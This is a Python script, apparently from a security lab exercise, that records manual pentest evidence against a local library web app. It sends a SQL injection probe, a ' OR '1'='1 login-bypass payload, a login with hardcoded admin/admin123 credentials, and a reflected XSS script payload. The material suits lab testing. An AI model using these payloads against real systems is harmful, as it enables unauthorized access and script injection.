#!/usr/bin/env python3
"""Capture manual pentest evidence via HTTP with session support."""

import http.cookiejar
import sys
import urllib.parse
import urllib.request
from pathlib import Path

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.122.1:5000"
TARGET = TARGET.rstrip("/")
OUT = Path(__file__).resolve().parent


def make_opener():
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    opener.addheaders = [("User-Agent", "LibrarySecurityLab-Evidence/1.0")]
    return opener, jar


def post_login(opener, username: str, password: str):
    data = urllib.parse.urlencode({"username": username, "password": password}).encode()
    req = urllib.request.Request(
        f"{TARGET}/login",
        data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    with opener.open(req) as resp:
        body = resp.read().decode(errors="replace")
        return resp.status, resp.url, body


def get_page(opener, path: str):
    with opener.open(f"{TARGET}{path}") as resp:
        return resp.status, resp.read().decode(errors="replace")


def main():
    lines = [f"Target: {TARGET}", "=" * 60, ""]

    opener, _ = make_opener()

    # 1. Quote probe
    opener1, _ = make_opener()
    status, url, body = post_login(opener1, "'", "ZAP")
    lines += [
        "TEST 1: SQLi probe (username=')",
        f"Status: {status}",
        f"Final URL: {url}",
        f"500 error avoided: {status != 500}",
        f"Login failed message: {'Invalid username' in body}",
        "",
    ]

    # 2. SQLi bypass
    opener2, _ = make_opener()
    status, url, body = post_login(opener2, "admin", "' OR '1'='1")
    bypass_ok = "/dashboard" in url or "Welcome" in body or "dashboard" in body.lower()
    lines += [
        "TEST 2: SQLi login bypass",
        f"Status: {status}",
        f"Final URL: {url}",
        f"Bypass successful: {bypass_ok}",
        "",
    ]

    # 3. Normal login + XSS
    opener3, jar = make_opener()
    status, url, body = post_login(opener3, "admin", "admin123")
    login_ok = "/dashboard" in url or "Welcome" in body
    lines += [
        "TEST 3: Normal login",
        f"Status: {status}",
        f"Final URL: {url}",
        f"Login successful: {login_ok}",
        "",
    ]

    xss_payload = "<script>alert('XSS')</script>"
    xss_path = f"/books?q={urllib.parse.quote(xss_payload)}"
    status, body = get_page(opener3, xss_path)
    lines += [
        "TEST 4: Reflected XSS (authenticated)",
        f"Path: {xss_path}",
        f"Status: {status}",
        f"Payload reflected unescaped: {xss_payload in body}",
        "",
    ]

    output = "\n".join(lines)
    out_file = OUT / "manual-tests-192.168.122.1.txt"
    out_file.write_text(output)
    print(output)
    print(f"Saved to {out_file}")


if __name__ == "__main__":
    main()
